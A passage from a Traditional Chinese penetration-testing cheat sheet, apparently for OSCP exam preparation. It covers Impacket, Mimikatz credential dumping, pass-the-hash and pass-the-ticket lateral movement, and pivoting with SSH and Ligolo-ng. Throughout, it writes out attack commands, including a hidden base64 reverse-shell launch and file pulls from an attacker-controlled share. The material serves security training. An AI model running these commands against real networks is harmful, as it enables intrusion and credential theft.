- [ ] 審核 RBCD 配置，尋找不合理的委派權限
- [ ] 使用 BloodHound 可視化委派關係與潛在攻擊路徑

### 2.5 Impacket 速查 (Linux -> Windows/AD)
Impacket 使用順序：先判斷手上的憑證能不能在目標服務驗證，再決定 dump secrets、遠端執行或 roasting。

#### 認證格式與常用參數
```bash
# 網域帳密
impacket-<tool> '<DOMAIN>/<USER>:<PASSWORD>@<TARGET_IP>'

# 本機帳密；`.` 或目標 hostname 代表 local account context
impacket-<tool> './<LOCAL_USER>:<PASSWORD>@<TARGET_IP>'
impacket-<tool> '<HOSTNAME>/<LOCAL_USER>:<PASSWORD>@<TARGET_IP>'

# Pass-the-Hash；LM hash 通常留空
impacket-<tool> '<DOMAIN>/<USER>@<TARGET_IP>' -hashes :<NTLM_HASH>
impacket-<tool> './<LOCAL_USER>@<TARGET_IP>' -hashes :<NTLM_HASH>

# Kerberos；需要 DNS/hosts 可解析 hostname/FQDN，不要只用 IP
export KRB5CCNAME=<USER>.ccache
impacket-<tool> -k -no-pass <HOSTNAME>.<DOMAIN>
```

- 密碼有 `!`, `@`, `:`, `$` 等特殊字元時，整段 target 用 single quote 包起來；仍解析失敗就省略 `:<PASSWORD>` 讓工具互動式輸入。
- 打 DC 或 Kerberos 相關工具時，優先加 `-dc-ip <DC_IP>`；名稱解析不穩時補 `/etc/hosts`。
- Impacket 指令在 Kali 常見前綴是 `impacket-`，舊環境可能是 `psexec.py`, `secretsdump.py`。

#### secretsdump：Local Admin vs Domain/DC
```bash
# 你是某台 member/standalone Windows 的 Local Admin：
# 匯出「該台主機」的 SAM、LSA secrets、cached logons
impacket-secretsdump './<LOCAL_ADMIN>:<PASSWORD>@<TARGET_IP>'
impacket-secretsdump './<LOCAL_ADMIN>@<TARGET_IP>' -hashes :<NTLM_HASH>

# 你有網域帳號，且該帳號是目標主機 local admin：
impacket-secretsdump '<DOMAIN>/<USER>:<PASSWORD>@<TARGET_IP>'
impacket-secretsdump '<DOMAIN>/<USER>@<TARGET_IP>' -hashes :<NTLM_HASH>

# 你有 DA / DCSync 權限，目標是 DC：
impacket-secretsdump -just-dc -dc-ip <DC_IP> '<DOMAIN>/<USER>:<PASSWORD>@<DC_IP>'
impacket-secretsdump -just-dc-user <TARGET_USER> -dc-ip <DC_IP> '<DOMAIN>/<USER>:<PASSWORD>@<DC_IP>'

# 已從 Windows 存出 hive，離線解析
impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL
```

判讀重點：
- **Local Admin 只能 dump 該台機器**：可拿 local users NTLM、LSA secrets、cached domain logons；不能直接 dump 整個 domain。
- **Dump DC/NTDS 需要 DC 上的高權限或 DCSync 權限**：通常是 Domain Admin、Administrators、或被授予複寫 ACL 的帳號。
- `-just-dc` 用 DRSUAPI 做 DCSync；若被擋再評估 `-use-vss`，但 VSS 會在 DC 上建立影子複本，動靜較大。
- 拿到 NTLM 後回到 PtH 驗證：`nxc smb`, `evil-winrm -H`, `impacket-wmiexec -hashes`。

#### 遠端執行工具選擇
| 工具 | 需求 | 特性 | 常用情境 |
| :--- | :--- | :--- | :--- |
| `impacket-psexec` | SMB 445、本機 admin、可建立服務 | 常拿到 SYSTEM，會上傳/建立 service | 想要穩定 shell |
| `impacket-smbexec` | SMB 445、本機 admin | 透過 service 執行命令，互動性較差 | psexec 被擋時試 |
| `impacket-wmiexec` | WMI/DCOM 135 + dynamic RPC、本機 admin | 不上傳 binary，通常是使用者權限 | 低干擾地執行命令 |
| `impacket-atexec` | SMB/RPC、本機 admin | 建立排程任務執行單次命令 | 只需跑一條指令 |
| `impacket-dcomexec` | DCOM 135 + dynamic RPC、本機 admin | 可選 MMC20/ShellWindows 等物件 | WMI/psexec 不通時試 |

```bash
impacket-psexec '<DOMAIN>/<USER>:<PASSWORD>@<TARGET_IP>'
impacket-smbexec '<DOMAIN>/<USER>:<PASSWORD>@<TARGET_IP>'
impacket-wmiexec '<DOMAIN>/<USER>:<PASSWORD>@<TARGET_IP>'
impacket-atexec '<DOMAIN>/<USER>:<PASSWORD>@<TARGET_IP>' 'whoami && hostname'
impacket-dcomexec -object MMC20 '<DOMAIN>/<USER>:<PASSWORD>@<TARGET_IP>' 'whoami'

# PtH 版本
impacket-psexec '<DOMAIN>/<USER>@<TARGET_IP>' -hashes :<NTLM_HASH>
impacket-wmiexec './<LOCAL_ADMIN>@<TARGET_IP>' -hashes :<NTLM_HASH>
```

#### Roasting / Kerberos 常用
```bash
# AS-REP Roasting：可匿名或已知帳密；取決於環境
impacket-GetNPUsers -dc-ip <DC_IP> -request -outputfile asreproast.hashes '<DOMAIN>/<USER>:<PASSWORD>'
impacket-GetNPUsers -dc-ip <DC_IP> -usersfile users.txt -no-pass -request '<DOMAIN>/'

# Kerberoasting：需要有效網域憑證
impacket-GetUserSPNs -dc-ip <DC_IP> -request -outputfile kerberoast.hashes '<DOMAIN>/<USER>:<PASSWORD>'

# 用密碼或 hash 換 TGT，再用 Kerberos 模式打服務
impacket-getTGT -dc-ip <DC_IP> '<DOMAIN>/<USER>:<PASSWORD>'
impacket-getTGT -dc-ip <DC_IP> '<DOMAIN>/<USER>' -hashes :<NTLM_HASH>
export KRB5CCNAME=<USER>.ccache
impacket-wmiexec -k -no-pass <HOSTNAME>.<DOMAIN>
```

Kerberos 排查：
- Kerberos 幾乎都吃 hostname/FQDN；用 IP 常失敗。
- 時間差太多會失敗；先檢查 `date` 與 DC 時間。
- `KDC_ERR_PREAUTH_REQUIRED` 代表該帳號不能 AS-REP roast，不是工具壞掉。

#### MSSQL 與檔案傳輸
```bash
# MSSQL Windows Auth
impacket-mssqlclient '<DOMAIN>/<USER>:<PASSWORD>@<MSSQL_IP>' -windows-auth

# MSSQL 內執行指令；需要權限允許 xp_cmdshell
SQL> enable_xp_cmdshell
SQL> xp_cmdshell whoami

# 1. impacket-mssqlclient 的 download/upload 功能
SQL> upload {from} {to}
SQL> download {from} {to}

# 2. Kali 開 SMB share 給 Windows 拉檔/丟檔
sudo impacket-smbserver share . -smb2support -username test -password test
# Windows 端取檔
copy \\<ATTACKER_IP>\share\nc.exe C:\Windows\Temp\nc.exe
net use \\<ATTACKER_IP>\share /user:test test
```

#### 常見錯誤速解
- **`STATUS_LOGON_FAILURE`**：帳密/hash 錯、domain/local context 錯；本機帳號改試 `./user` 或 `<HOSTNAME>/user`。
- **`STATUS_ACCESS_DENIED`**：帳號可登入但不是目標本機 admin，或 UAC remote restrictions 擋 local admin token。
- **`STATUS_SHARING_VIOLATION` / service 建立失敗**：`psexec` 被擋或服務權限不足；改試 `wmiexec`, `atexec`, `dcomexec`。
- **`rpc_s_access_denied`**：WMI/DCOM 權限不足、防火牆或 RPC dynamic ports 被擋；改用 SMB/WinRM 或換目標。
- **`KRB_AP_ERR_SKEW`**：時間不同步；修正攻擊機時間後重試。
- **`[-] RemoteOperations failed` in `secretsdump`**：Remote Registry/ADMIN$ 被擋、權限不足、AV/EDR 阻擋；可改用 `reg save` 離線 dump。

### 3. 橫向移動 (Lateral Movement)
取得一組憑證 (明文密碼或 Hash) 後，目標是在網域中移動，尋找更高權限的帳號或可直接攻擊 DC 的機器。

- **PsExec / psexec.py**:
  - 最經典的橫向移動工具，透過 SMB 服務上傳並執行一個 Service。需要目標主機的本地管理員權限。
  ```powershell
  # Windows 原生 PsExec (SysInternals)
  # 參數 -i -s -h 分別代表互動式、以 SYSTEM 權限執行、在 UAC 啟用的系統上提升權限
  .\PsExec.exe \\<TARGET_IP> -u <DOMAIN>\<USER> -p <PASSWORD> cmd.exe
  ```
  ```bash
  # Impacket (Linux)
  impacket-psexec <DOMAIN>/<USER>:<PASSWORD>@<TARGET_IP>
  ```

- **Pass-the-Hash (PtH)**:
  - 如果只有 NTLM Hash，沒有明文密碼，依然可以進行驗證，這是 Windows 網域中最常見的攻擊手法。
  ```bash
  # 使用 Impacket 工具搭配 -hashes 參數，LM hash 通常為空
  impacket-psexec <DOMAIN>/<USER>@<TARGET_IP> -hashes :<NTLM_HASH>
  impacket-wmiexec <DOMAIN>/<USER>@<TARGET_IP> -hashes :<NTLM_HASH>
  ```

- **WinRM (Windows Remote Management)**:
  - 若目標主機開啟了 WinRM (Port 5985/5986)，可用 PowerShell 進行遠端管理，更為隱蔽。
  - **Windows 原生指令 (cmd/powershell)**:
    - **winrs (CMD)**:
      ```cmd
      # 在遠端主機上執行單一指令
      winrs -r:<TARGET_IP> -u:<USER> -p:<PASSWORD> whoami
      ```
    - **Enter-PSSession (PowerShell)**:
      ```powershell
      # 進入互動式的遠端 PowerShell 會話 (類似 SSH)
      $pass = ConvertTo-SecureString "<PASSWORD>" -AsPlainText -Force
      $cred = New-Object System.Management.Automation.PSCredential ("<DOMAIN>\<USER>", $pass)
      Enter-PSSession -ComputerName <TARGET_IP> -Credential $cred
      ```
    - **New-PSSession & Invoke-Command (PowerShell)**:
      ```powershell
      # 建立持久性的會話 (Session) 並在其中執行指令
      $sess = New-PSSession -ComputerName <TARGET_IP> -Credential $cred
      Invoke-Command -Session $sess -ScriptBlock { whoami; hostname }
      # 從遠端 Session 下載檔案
      Copy-Item -Path "C:\temp\passwords.txt" -Destination "D:\LocalFolder\" -FromSession $sess
      ```
    - **New-CimSession & Invoke-CimMethod (WMI/CIM 遠端執行)**:
      ```powershell
      # 1. 建立憑證物件
      $username = '<DOMAIN>\<USER>'
      $password = '<PASSWORD>'
      $secstr = ConvertTo-SecureString $password -AsPlaintext -Force
      $cred = New-Object System.Management.Automation.PSCredential $username, $secstr

      # 2. 設定協議 (DCOM 用於傳統 WMI 135 Port; WSMan 用於 WinRM 5985 Port)
      $options = New-CimSessionOption -Protocol DCOM
      $session = New-Cimsession -ComputerName <TARGET_IP> -Credential $cred -SessionOption $options

      # 3. 定義要執行的指令 (例如 Base64 編碼的 Reverse Shell)
      $command = 'powershell -nop -w hidden -e <BASE64_PAYLOAD>'

      # 4. 使用 Invoke-CimMethod 呼叫 Win32_Process 的 Create 方法執行指令
      Invoke-CimMethod -CimSession $session -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine = $command}
      ```
  - **evil-winrm** (Linux 上的利器):
    ```bash
    evil-winrm -i <TARGET_IP> -u <DOMAIN>\<USER> -p <PASSWORD>
    # 也可以傳遞 Hash
    evil-winrm -i <TARGET_IP> -u <USER> -H <NTLM_HASH>
    ```

- **DCOM (Distributed Component Object Model)**:
  - **原理**: 利用 Windows 的 DCOM 機制，遠端實例化 COM 物件並呼叫其方法來執行指令。這通常需要目標主機的本地管理員權限，且 TCP 135 Port 需開啟。
  - **MMC20.Application**: 最常用的 DCOM 物件之一。
    - **Windows PowerShell 實作**:
      ```powershell
      # 1. 遠端建立 MMC 物件實例
      $dcom = [System.Activator]::CreateInstance([type]::GetTypeFromProgID("MMC20.Application.1","<TARGET_IP>"))
      
      # 2. 透過 ExecuteShellCommand 執行指令 (參數 "7" 代表視窗隱藏)
      $dcom.Document.ActiveView.ExecuteShellCommand("cmd.exe", $null, "/c <COMMAND>", "7")
      ```
    - **Impacket (Linux)**:
      ```bash
      impacket-dcomexec -object MMC20 <DOMAIN>/<USER>:<PASSWORD>@<TARGET_IP> "whoami"
      ```

- **Pass-the-Ticket (PtT)**:
  - 在已取得權限的主機上用 Mimikatz 導出 Kerberos 票據 (`.kirbi` 檔)，然後在另一台機器上注入這些票據來冒充使用者，繞過密碼驗證。
  1. **導出票據**:
     ```powershell
     mimikatz # privilege::debug
     mimikatz # sekurlsa::tickets /export
     ```
  2. **注入票據**: 將 `.kirbi` 檔複製到新機器上。
     ```powershell
     mimikatz # kerberos::ptt <ticket.kirbi>
     ```
  3. **驗證**: `klist` 查看票據，然後即可訪問該票據對應的服務，如 `dir \\<SERVER>\C$`.

- **Overpass-the-Hash (Pass-the-Key)**:
  - **原理**: 本質是 PtH 的 Kerberos 版本。利用已有的使用者 NTLM Hash 或 AES Key，向 KDC 請求一個 TGT (Ticket Granting Ticket)，然後將該票據注入目前會話。這允許在不支援 NTLM 的環境（或需要 Kerberos 的服務）中進行橫向移動。
  - **攻擊流程**:
    1. **獲取 TGT 並開啟新 Session (Mimikatz)**:
       ```powershell
       # 此指令會彈出一個新的 cmd/powershell 視窗
       sekurlsa::pth /user:<USER> /domain:<DOMAIN> /ntlm:<NTLM_HASH> /run:powershell
       ```
    2. **(替代方案) 使用 Rubeus 請求並注入**:
       ```powershell
       .\Rubeus.exe asktgt /user:<USER> /domain:<DOMAIN> /ntlm:<NTLM_HASH> /ptt
       ```
    3. **驗證與觸發 Kerberos 流程 (在新開啟的視窗中)**:
       ```powershell
       klist # 剛開始可能只有 TGT，或甚至為空（取決於工具）
       
       # 執行網路操作，系統會自動拿 TGT 去換取目標服務的 TGS (Service Ticket)
       net use \\<TARGET_HOSTNAME>\c$ 
       
       klist # 此時應可看到 TGT 以及對應目標機器的 TGS Ticket
       ```
    4. **執行遠端指令 (PsExec)**:
       由於目前的 Session 已持有 TGT，當執行 `PsExec` 時，系統會自動向 TGS 請求服務票據進行認證。
       ```powershell
       # 建議使用 Hostname，Kerberos 對 IP 的支援較差
       .\PsExec.exe \\<TARGET_HOSTNAME> cmd.exe
       ```
       > **注意**: 如果 `PsExec` 認證失敗，請確保使用的是 **Hostname** 而非 IP（Kerberos 偏好 Hostname），或檢查目標是否允許該使用者的存取。

### 4. AD 攻擊失敗排查清單

在實戰 AD 攻擊中，常見的失敗狀況與解決方案：

**❌ Kerberoasting 找不到目標帳號**
- 症狀：`GetUserSPNs` 或 `Rubeus kerberoast` 找不到帳號。
- 排查：
  1. 確認是否已取得有效的網域憑證：`whoami /all` 確認 SID
  2. 列舉所有有 SPN 的帳號：`Get-ADUser -Filter {ServicePrincipalName -ne $null}`
  3. 檢查帳號是否被禁用：`Get-ADUser <USERNAME> -Properties Enabled`
  4. 驗證 TGT 是否有效：`klist` 查看現有 Ticket
- 替代方案：改用 AS-REP Roasting 或尋找其他橫向移動方式

**❌ AS-REP Roasting 失敗**
- 症狀：無法請求 TGT，或得到錯誤訊息 "KDC_ERR_PREAUTH_REQUIRED"。
- 原因：帳號已啟用 Kerberos 預驗證（此為預設設定）。
- 排查：
  1. 確認目標帳號是否確實設置了 `DONT_REQ_PREAUTH` flag：
     ```powershell
     Get-ADUser <USERNAME> -Properties userAccountControl | select userAccountControl
     # 若包含 4194304 (0x400000)，則表示已禁用預驗證
     ```
  2. 使用 BloodHound 搜尋已禁用預驗證的帳號
- 替代方案：Password Spray、ACL/Share 枚舉、憑證重用或其他合規路線。

**❌ Pass-the-Hash 失敗 / SMB 連接被拒**
- 症狀：`impacket-psexec` 或 `evil-winrm` 出現「Access Denied」或「登入失敗」。
- 排查：
  1. 確認目標機器是否啟用 SMB Signing：
     ```bash
     nmap --script smb-security-mode -p 445 <TARGET>
     ```
     SMB Signing 主要會影響 NTLM Relay，不代表 PtH 一定失敗；PtH 更常見的失敗原因是帳號不是目標本機管理員、hash/domain 格式錯、UAC 遠端限制或服務被防火牆擋住。
  2. 確認使用者是否具備目標機器的本地管理員權限：
     ```powershell
     # 在有效憑證的情況下測試
     Test-Path \\<TARGET_IP>\c$
     ```
  3. 嘗試不同的工具與協議：
     - `impacket-wmiexec`（使用 WMI/DCOM，行為與 `psexec` 不同）
     - `evil-winrm`（使用 WinRM 5985，更隱蔽）
     - 原生 Windows `runas` 或 `net use` 命令
  4. 檢查防火牆：確認 Port 445, 5985, 135 等是否開放
- 替代方案：嘗試 Overpass-the-Hash 或 Kerberos 委派攻擊

**❌ Delegation 攻擊無法利用**
- 症狀：Unconstrained Delegation 枚舉成功，但無法竊取高權限 TGT。
- 原因：高權限帳號（如 Domain Admin）未連接到該機器。
- 排查：
  1. 確認機器確實配置了 Unconstrained Delegation：
     ```powershell
     Get-ADComputer <COMPUTER> -Properties TrustedForDelegation
     ```
  2. 檢查是否有活動會話：
     ```powershell
     Get-NetSession -ComputerName <COMPUTER_NAME>
     ```
  3. 若無活動會話，可嘗試：
     - 強制觸發高權限帳號的連接（如通知 Domain Admin 訪問資源）
     - 改用 Constrained Delegation（若該機器有配置）
- 替代方案：改用 RBCD 或其他 AD 漏洞

**❌ Mimikatz lsadump::dcsync 失敗**
- 症狀：執行 DCSync 得到「Access Denied」或「RPC 伺服器無法使用」。
- 原因：
  1. 帳號無 DCSync 權限（需要 `DS-Replication-Get-Changes` 與 `DS-Replication-Get-Changes-All` 權限）
  2. 防火牆阻擋 RPC 通信（Port 135, 49152-65535）
- 排查：
  1. 驗證帳號權限：
     ```powershell
     Get-ADUser <USERNAME> | select nTSecurityDescriptor
     # 或使用 AD Explorer 確認 ACL
     ```
  2. 檢查 DC 連接性：`Test-NetConnection -ComputerName <DC_IP> -Port 135`
  3. 嘗試從 DC 本地執行（若已取得 DC Shell）
- 替代方案：若已取得 Domain Admin，直接從 DC 本地執行 `ntdsutil` 或 `secretsdump`

**快速檢查清單**
```
[ ] 確認網域連接與 DNS 解析
[ ] 驗證當前帳號的網域成員身份
[ ] 確保 Kerberos 票據有效（klist）
[ ] 檢查目標服務的防火牆與開放 Port
[ ] 使用 BloodHound 視覺化可能的攻擊路徑
[ ] 嘗試多個工具與協議（SMB vs WinRM vs LDAP）
[ ] 記錄所有失敗嘗試的詳細錯誤訊息，用於後續調試
```

<a id="sec-8"></a>

## 8. Shell 後流程與憑證回收 (Post-Exploitation)

> OSCP 目標是取得 proof、提交控制台、回收可用 credentials、寫出可重現報告；持久化通常不是拿分優先項。

### 考試只做這些
- 取得 `local.txt`/`proof.txt` 後立刻提交控制台。
- 截圖包含 proof 內容、互動式 shell、IP/hostname/目前使用者。
- 保存 exploit 修改處、payload 產生方式、憑證來源與重現步驟。
- 已取得 DA 或 DC 權限時，用第 7 章的 DCSync/`secretsdump` 取證；不做 Golden Ticket、Silver Ticket、Sticky Keys、SUID shell、Run key。

### Mimikatz 快速用法（已授權 Windows / AD）
> 使用條件：已取得 Windows 高權限，或已有 AD 複寫權限。

#### 使用前判斷
- [ ] 是否已取得本機 Administrator / SYSTEM？普通使用者跑 `sekurlsa` 多半只會 `Access denied`。
- [ ] 目標是 standalone 還是 AD？Standalone 主要看本機 SAM/LSASS；AD 才看 Kerberos tickets、DCSync、PtH/PtT。
- [ ] 這台主機是否真的值得 dump？優先 dump 有登入過管理員、服務帳號、跳板角色、DC 或管理工作站的機器。
- [ ] 有沒有更穩的替代路線？若 AV 擋 Mimikatz，先考慮 `secretsdump`、`reg save` 離線 dump、或直接重用已取得的明文密碼/hash。
- [ ] Mimikatz 互動模式是否輸入/回顯怪怪的？若 listener 用了 `rlwrap`，先改普通 `nc`，或用一行模式輸出 log。
- [ ] 已記錄來源？每組 hash/密碼要記下「在哪台機器、哪個工具、哪個帳號上下文」取得，避免報告時說不清楚。

#### 基本啟動與常用模組
```powershell
.\mimikatz.exe
mimikatz # privilege::debug
mimikatz # token::elevate
mimikatz # sekurlsa::logonpasswords
mimikatz # exit
```

一行模式適合短暫 shell，並把輸出寫到 `mimikatz.log`：
```powershell
.\mimikatz.exe "log" "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "sekurlsa::tickets /export" "exit"
```

#### 用途對照表
| 目標 | 前提 | 指令 | 看什麼 |
| :--- | :--- | :--- | :--- |
| 讀 LSASS 中的登入憑證 | 本機 admin/SYSTEM，LSASS 可讀 | `sekurlsa::logonpasswords` | `msv` 的 NTLM、可能的明文密碼、登入過的 domain/local users |
| 讀 Kerberos 金鑰 | 本機 admin/SYSTEM，目標使用者有 Kerberos session | `sekurlsa::ekeys` | `aes256_hmac`、`aes128_hmac`、NTLM；可供 Kerberos auth 或 Rubeus 使用 |
| 匯出票據 | 本機 admin/SYSTEM | `sekurlsa::tickets /export` | `.kirbi` 檔、使用者、服務 SPN、到期時間 |
| 注入票據 | 已有可用 `.kirbi` | `kerberos::ptt <ticket.kirbi>` | `klist` 是否出現 ticket；是否能存取對應服務 |
| 本機 SAM hash | 本機 admin/SYSTEM | `lsadump::sam` | local users 的 NTLM hash，常用於 standalone PtH |
| LSA secrets | 本機 admin/SYSTEM | `lsadump::secrets` | service account、autologon、cached/domain secret 線索 |
| DCSync | Domain Admin 或具 DCSync ACL | `lsadump::dcsync /domain:<DOMAIN> /user:<USER>` | 目標網域帳號 NTLM/AES；通常抓 `Administrator` 或高價值使用者 |
| Overpass-the-Hash | 已有使用者 NTLM/AES，能連 DC | `sekurlsa::pth /user:<USER> /domain:<DOMAIN> /ntlm:<NTLM_HASH> /run:cmd.exe` | 新開 session 是否能拿 Kerberos ticket |

#### 典型流程
1. **本機 Windows 提權後**：先確認權限與架構。
   ```cmd
   whoami /all
   hostname
   systeminfo | findstr /B /C:"OS Name" /C:"System Type"
   ```
2. **若是 standalone / 非 AD 機器**：優先取本機 hash 與登入痕跡。
   ```powershell
   mimikatz # privilege::debug
   mimikatz # token::elevate
   mimikatz # sekurlsa::logonpasswords
   mimikatz # lsadump::sam
   mimikatz # lsadump::secrets
   ```
3. **若是 AD 成員機**：看誰登入過、是否有 service account 或 admin token。
   ```powershell
   mimikatz # privilege::debug
   mimikatz # sekurlsa::logonpasswords
   mimikatz # sekurlsa::ekeys
   mimikatz # sekurlsa::tickets /export
   ```
4. **若已取得高價值 hash**：回到第 7 章橫向移動，用 SMB/WinRM/WMI/PsExec 驗證。
   ```bash
   nxc smb <TARGETS> -u <DOMAIN>\<USER> -H <NTLM_HASH> -d <DOMAIN>
   nxc smb <TARGETS> -u <LOCAL_USER> -H <NTLM_HASH> --local-auth
   evil-winrm -i <TARGET_IP> -u <DOMAIN>\<USER> -H <NTLM_HASH>
   impacket-wmiexec <DOMAIN>/<USER>@<TARGET_IP> -hashes :<NTLM_HASH>
   ```
5. **若已取得 DA / DCSync 權限**：優先從 Kali 用 `secretsdump`，Windows shell 上才用 Mimikatz DCSync。
   ```powershell
   mimikatz # lsadump::dcsync /domain:<DOMAIN> /user:<DOMAIN_ADMIN_OR_TARGET_USER>
   ```

#### 離線替代（Mimikatz 被擋時）
若工具被 AV 擋，但你已經是本機 admin，可以把 registry hive 存出來後離線解析：
```cmd
reg save HKLM\SAM C:\Windows\Temp\sam.save
reg save HKLM\SYSTEM C:\Windows\Temp\system.save
reg save HKLM\SECURITY C:\Windows\Temp\security.save
```
```bash
impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL
```

#### 輸出判讀重點
- `msv` 區塊的 `NTLM` 是 PtH 最常用的 hash；`SHA1`/`DPAPI` 不是 SMB PtH 入口。
- `wdigest` 明文密碼在新系統通常沒有，不要因為沒看到 cleartext 就卡住。
- `kerberos` / `sekurlsa::ekeys` 的 AES key 可用於 Kerberos-based tooling；比 NTLM 更適合純 Kerberos 場景。
- `.kirbi` 票據只對特定使用者、服務與時間有效；匯出後要用 `klist` 驗證，不要盲打。
- DCSync 成功代表 AD 複寫權限成立；失敗通常是 ACL 不夠、domain 名稱/DC 連線錯、RPC 被擋。

#### 失敗排查
- **`Privilege '20' OK` 沒出現**：不是高權限 shell，或 UAC token 未提升；換 Administrator shell、PsExec `-s`、或先完成本機提權。
- **`sekurlsa::logonpasswords` Access Denied**：確認 x64/x86 版本匹配、是否 SYSTEM、LSASS 是否被 PPL 保護。
- **沒看到想要的帳密**：該使用者可能沒登入過這台；換有管理員互動登入的主機、看 `quser`/`qwinsta`/BloodHound session。
- **PtH 成功登入但不能拿 shell**：帳號可能不是目標本機 admin；先用 `nxc smb --shares`、`C$`、WinRM 5985 驗證權限與服務。
- **DCSync Access Denied**：不是 DA 不一定能 DCSync；檢查 `Replicating Directory Changes` ACL 或改走 ACL abuse/BloodHound 路徑。

<a id="sec-9"></a>

## 9. 傳輸、隧道與轉發 (Tunneling & Port Forwarding)

當我們攻下一台擁有多張網卡的主機 (Pivot Host) 時，通常需要透過它作為跳板，去存取我們無法直接連線的內部網路。這時就需要用到各種轉發與隧道技術。

### 9.0 Pivot 選擇卡：先判斷流向，再選工具

| 情境 | 首選 | 判斷與限制 |
| :--- | :--- | :--- |
| 攻擊機需要像在同一個網段直接掃描/連線 | Ligolo-ng | 建立 TUN route；適合 `nmap`、`nxc`、SMB、WinRM、RDP |
| 只需把一個 localhost service 拉回 Kali | SSH `-L` 或 Chisel `R:PORT:127.0.0.1:PORT` | 先確認服務只綁 localhost；不必為單一 port 建完整 VPN |
| Pivot host 可連內網，但內網目標不能回連 Kali | Bind shell 或 Ligolo listener | 方向是 Kali → tunnel → target，或 target → pivot → listener → Kali |
| 目標只能對外連 HTTP/HTTPS | Chisel | 用 HTTP tunnel；先確認 target 能連到攻擊機 listener |
| 只有 SOCKS 可用 | Proxychains / SSH `-D` | 使用 `nmap -sT` / `--unprivileged`；SYN scan 不適合 SOCKS |
| 需要第二層 pivot | Ligolo listener 或 Chisel reverse | 先畫出每一跳的 source、destination、listener 與 route |
| 想用 Metasploit autoroute | 不使用 | 考試限制下改用 Ligolo-ng、Chisel、SSH、socat |

**Pivot 建立後固定驗證：**

```text
1. 確認 agent/session 還活著
2. 確認 route 指向「pivot 後方」網段，不是自己已經直連的網段
3. 先 ping / TCP connect 單一 port
4. 再掃小範圍的高價值 port：445, 3389, 5985, 22, 80, 1433, 3306
5. 連線成功後把內網 hostname、domain、credentials 回收到 AD / loot 表
```

不要把「tunnel 成功」當成「目標可攻擊」；每一層都要分開驗證 routing、name resolution、service access 與 authentication。

### A. 本地轉發 (Local Port Forwarding)
**情境**: 將**遠端網路**的某個服務 (如 DB 的 3306 port) 映射到**我們本機**的某個 port，方便我們用本地工具直接連線。
**指令在攻擊機上執行。**

- **SSH 本地轉發 (`-L`)**:
  ```bash
  # 將遠端 10.10.10.100:3306 映射到本機的 8080 port，需有 pivot-host 的 SSH 登入權限
  ssh -N -L 8080:10.10.10.100:3306 user@pivot-host
  ```
  > `-N` 表示不執行遠端指令，只做轉發。現在從攻擊機連線 `localhost:8080` 就等於連線內網的 `10.10.10.100:3306`。

### B. 遠端轉發 (Remote Port Forwarding)
**情境**: 我們在內網中取得一個 Shell，但需要讓**外網的攻擊機**能夠存取到**內網的某個服務**。常用於建立 Reverse Shell 的連線通道或讓外部存取內部 Web 服務。
**指令在跳板機 (Pivot Host) 上執行。**

- **SSH 遠端轉發 (`-R`)**:
  ```bash
  # 將內網主機 192.168.1.10:80 服務，開放到外網攻擊機的 8080 port
  ssh -N -R 8080:192.168.1.10:80 user@attacker-host
  ```
  > 現在攻擊機訪問自己的 `localhost:8080`，流量就會被轉發到內網的 `192.168.1.10:80`。

### C. 動態轉發 (Dynamic Port Forwarding / SOCKS Proxy)
**情境**: 我們不想一個個轉發 port，而是希望將本機的任意流量都透過跳板機送入內網，就像 VPN 一樣。

- **SSH 本地動態轉發 (`-D`)**:
  ```bash
  # 在本機 1080 port 建立一個 SOCKS 代理，所有送往此 port 的流量都會被轉發到 pivot-host
  ssh -N -D 1080 user@pivot-host
  ```
- **SSH 遠端動態轉發 (`-R`)**:
  - **需求**: OpenSSH 7.6+ (現代系統通常都支援)。
  - **情境**: 在跳板機上執行，讓攻擊機端開啟一個 SOCKS 代理直接進入內網。
  ```bash
  # 在跳板機執行，攻擊機的 1080 port 會變成 SOCKS 代理
  ssh -N -R 1080 user@attacker-host
  ```
- **使用 Proxychains**: 設定 `proxychains` 將工具流量導向 SOCKS 代理。
  1.  編輯 `/etc/proxychains4.conf`，在末尾加入 `socks5 127.0.0.1 1080`。
  2.  在任何你想要代理的指令前加上 `proxychains`，例如：
       `proxychains nmap -sT 192.168.1.0/24`

### D. 常用隧道工具

- **Ligolo-ng (新版優先，VPN 式 pivot)**:
  - **定位**: 使用 TUN interface 建立類似 VPN 的 L3 隧道，不需要 `proxychains`；成功後 `nmap`、`smbclient`、`nxc`、`evil-winrm`、`xfreerdp3` 都可以直接打內網 IP。
  - **權限**: agent 端不需要 root/Admin；proxy/攻擊機端要能建立 TUN interface，Kali 上通常直接用 `sudo` 啟動 proxy 最省事。proxy 與 agent 盡量使用同版本。
  - **快速流程（`autoroute`）**:
    ```bash
    # 攻擊機 / Kali
    sudo ligolo-proxy -selfcert

    # 在 ligolo-ng console 取得 self-signed cert fingerprint（比 -ignore-cert 乾淨）
    certificate_fingerprint

    # 目標 / pivot host
    ./agent -connect <ATTACKER_IP>:11601 -accept-fingerprint <FINGERPRINT>
    # 憑證驗證失敗時：
    ./agent -connect <ATTACKER_IP>:11601 -ignore-cert -retry

    # 回到 proxy console
    session
    [Agent : <PIVOT>] » ifconfig
    [Agent : <PIVOT>] » autoroute
    ```
  - `autoroute` 會列出 agent 看得到的網段，選要打的內網，建立或重用 interface，並可直接啟動 tunnel。成功後直接從攻擊機掃描/連線：
    ```bash
    ip route
    ping -c 1 <INTERNAL_IP>
    nmap --unprivileged -n -sV -p 445,3389,5985 <INTERNAL_IP>
    nxc smb <INTERNAL_SUBNET>/24
    ```
  - **手動 fallback（`autoroute` 不順時）**:
    ```bash
    # proxy console；長指令也可用短 alias
    interface_create --name ligolo0
    # alias: ifcreate --name ligolo0

    session
    [Agent : <PIVOT>] » ifconfig
    [Agent : <PIVOT>] » tunnel_start --tun ligolo0
    # alias: start --tun ligolo0

    route_add --name ligolo0 --route <INTERNAL_NET>/<CIDR>
    iflist
    ```
    > 常用 alias: `ifcreate`, `iflist`, `ifdel`, `route_add`, `route_del`, `start`, `stop`。
  - **打 agent 自己的 localhost**: Ligolo-ng 有 magic CIDR `240.0.0.0/4`，加一條 `/32` route 後可打 pivot host 的 `127.0.0.1` 服務。
    ```bash
    route_add --name ligolo0 --route 240.0.0.1/32
    nmap --unprivileged -n -sV 240.0.0.1
    ```
  - **Reverse shell / double pivot listener**: 在 agent 上開 port，轉回 proxy 本機 port；也可讓第二層 agent 透過第一層 pivot 連回來。
    ```bash
